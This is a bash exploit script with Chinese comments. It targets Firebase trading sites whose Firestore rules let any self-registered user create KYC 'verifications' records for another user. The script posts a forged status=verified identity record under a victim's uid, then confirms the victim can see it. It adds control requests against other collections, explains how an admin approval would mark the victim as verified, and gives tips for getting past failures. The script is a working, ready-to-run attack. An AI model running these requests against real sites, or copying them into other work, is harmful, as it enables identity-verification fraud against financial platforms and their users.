#!/usr/bin/env bash
# Firestore verifications 跨用户写入 + 自定 status=verified（KYC 审核队列投毒）
# 适配：任何前端直连 Firestore 原生模式、KYC 提交走 verifications 集合的 Firebase 交易站
#
# 前置条件
#   - 目标 Firebase 项目开启自助注册（identitytoolkit accounts:signUp 可用）
#   - projectId / web apiKey 从目标 /__/firebase/init.json 现取（本条目不存原值）
#   - 两个账号：B=写入方（普通 role=client）、A=受害者（需其 uid + 邮箱）
#
# 用法：
#   export TARGET="https://<target>"
#   export PROJECT_ID="<projectId>"
#   export KEY="<public web apiKey>"
#   export B_IDT="<B idToken>"  B_UID="<B uid>"
#   export A_UID="<victim uid>" A_EMAIL="<victim email>"
#   export A_IDT="<victim idToken>"     # 只用于第 3 步验证受害者可见
#   bash firestore_verifications_kyc_queue_poison.sh
set -uo pipefail

BASE="https://firestore.googleapis.com/v1/projects/${PROJECT_ID}/databases/(default)/documents"
DOC_ID="QA-KYC-$(date +%s)"   # 任意合法 documentId，重复会 409

# ---------------------------------------------------------------------------
# 0) 取 firebaseConfig（确认 projectId / apiKey / 集合名）
# ---------------------------------------------------------------------------
# curl -sS "${TARGET}/__/firebase/init.json"
# grep -oE '"(projectId|apiKey)":"[^"]+"'
# 再从主 bundle grep 'verifications' 确认集合名与字段（userId/userEmail/status/fullName/idNumber/...）

# ---------------------------------------------------------------------------
# 1) 自助注册两个账号拿 idToken / localId（B 必须为 role=client）
# ---------------------------------------------------------------------------
# curl -sS "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=${KEY}" \
#   -H 'Content-Type: application/json' \
#   -d '{"email":"<newB>@example.com","password":"<PASS>","returnSecureToken":true}'
# 需要 A 的 idToken 时同样 signUp/signInWithPassword 一次

# ---------------------------------------------------------------------------
# 2) 核心：B 用自己 idToken 为受害者 A 创建 status=verified 的 KYC 记录
#    规则漏配点：create 未校验 request.resource.data.userId == request.auth.uid，
#                也未强制 status == 'pending'
# ---------------------------------------------------------------------------
echo "[*] B 冒名写入 A 的 verifications 记录 docId=${DOC_ID}"
curl -sS -i -X POST \
  "${BASE}/verifications?documentId=${DOC_ID}&key=${KEY}" \
  -H "Authorization: Bearer ${B_IDT}" \
  -H 'Content-Type: application/json' \
  --data-binary @- <<JSON
{
  "fields": {
    "userId":         {"stringValue": "${A_UID}"},
    "userEmail":      {"stringValue": "${A_EMAIL}"},
    "frontImageUrl":  {"stringValue": "https://example.com/f.jpg"},
    "backImageUrl":   {"stringValue": "https://example.com/b.jpg"},
    "selfieImageUrl": {"stringValue": "https://example.com/s.jpg"},
    "documentType":   {"stringValue": "id_card"},
    "status":         {"stringValue": "verified"},
    "fullName":       {"stringValue": "QA-EVIL"},
    "idNumber":       {"stringValue": "QA1111"},
    "submittedAt":    {"timestampValue": "2026-11-10T03:47:14Z"},
    "createdAt":      {"timestampValue": "2026-11-10T03:47:14Z"}
  }
}
JSON
# 判据：HTTP 200，响应 {"name":"projects/<PID>/databases/(default)/documents/verifications/<DOC_ID>"}

# ---------------------------------------------------------------------------
# 3) 受害者 A 用自己的 idToken 回读该文档 → 证明跨用户落库且 A 侧可见
# ---------------------------------------------------------------------------
echo "[*] A 回读同一文档"
curl -sS "${BASE}/verifications/${DOC_ID}?key=${KEY}" \
  -H "Authorization: Bearer ${A_IDT}"
# 判据：HTTP 200，fields.userId == A_UID，fields.status == "verified"，
#       fullName/idNumber 为上面写入的值

# ---------------------------------------------------------------------------
# 4) 负控：B 自读该文档应 403（读侧按 userId 隔离，属预期，不算漏洞失败）
# ---------------------------------------------------------------------------
echo "[*] B 自读（预期 403 PERMISSION_DENIED）"
curl -sS -o /dev/null -w '%{http_code}\n' \
  "${BASE}/verifications/${DOC_ID}?key=${KEY}" \
  -H "Authorization: Bearer ${B_IDT}"

# ---------------------------------------------------------------------------
# 5) 对照：同 token 对其它集合冒名写，应为 403（证明是 verifications 规则漏配）
# ---------------------------------------------------------------------------
# curl -sS -i -X POST "${BASE}/earnSubscriptions?documentId=CTRL-1&key=${KEY}" \
#   -H "Authorization: Bearer ${B_IDT}" -H 'Content-Type: application/json' \
#   -d "{\"fields\":{\"userId\":{\"stringValue\":\"${A_UID}\"}}}"
# curl -sS -i -X POST "${BASE}/trades?documentId=CTRL-2&key=${KEY}" \
#   -H "Authorization: Bearer ${B_IDT}" -H 'Content-Type: application/json' \
#   -d "{\"fields\":{\"userId\":{\"stringValue\":\"${A_UID}\"}}}"
# 两次都应 403 PERMISSION_DENIED

# ---------------------------------------------------------------------------
# 影响链（管理端视角，本次未触发最后一步）
# ---------------------------------------------------------------------------
# 管理端 Identity Verification 列表订阅的就是 verifications 集合，
# 批准/拒绝时按「文档里的 userId」去写 users/{doc.userId}.verificationStatus。
# 因此：攻击者写入的 userId=A + status=verified 会作为 A 的实名材料出现在审核队列，
# 管理员一旦点「通过」，A 的实名状态就被写成 verified/approved（材料是伪造的）。
#
# 失败时的常见原因：
#   - 403 PERMISSION_DENIED：规则已收紧（要求 userId==auth.uid 或 status=='pending'），
#     或 idToken 失效/不是该项目的 idToken；
#   - 401 UNAUTHENTICATED：Authorization 头缺失 / token 过期（重新 signInWithPassword）；
#   - 400 INVALID_ARGUMENT：字段类型不对（timestampValue 必须 RFC3339，stringValue 必须字符串）；
#   - 409 ALREADY_EXISTS：documentId 重复，换一个；
#   - 200 但 A 读不到：docs 写错集合 / 管理端与用户端用的不是同一集合，先 grep 前端 bundle 确认。
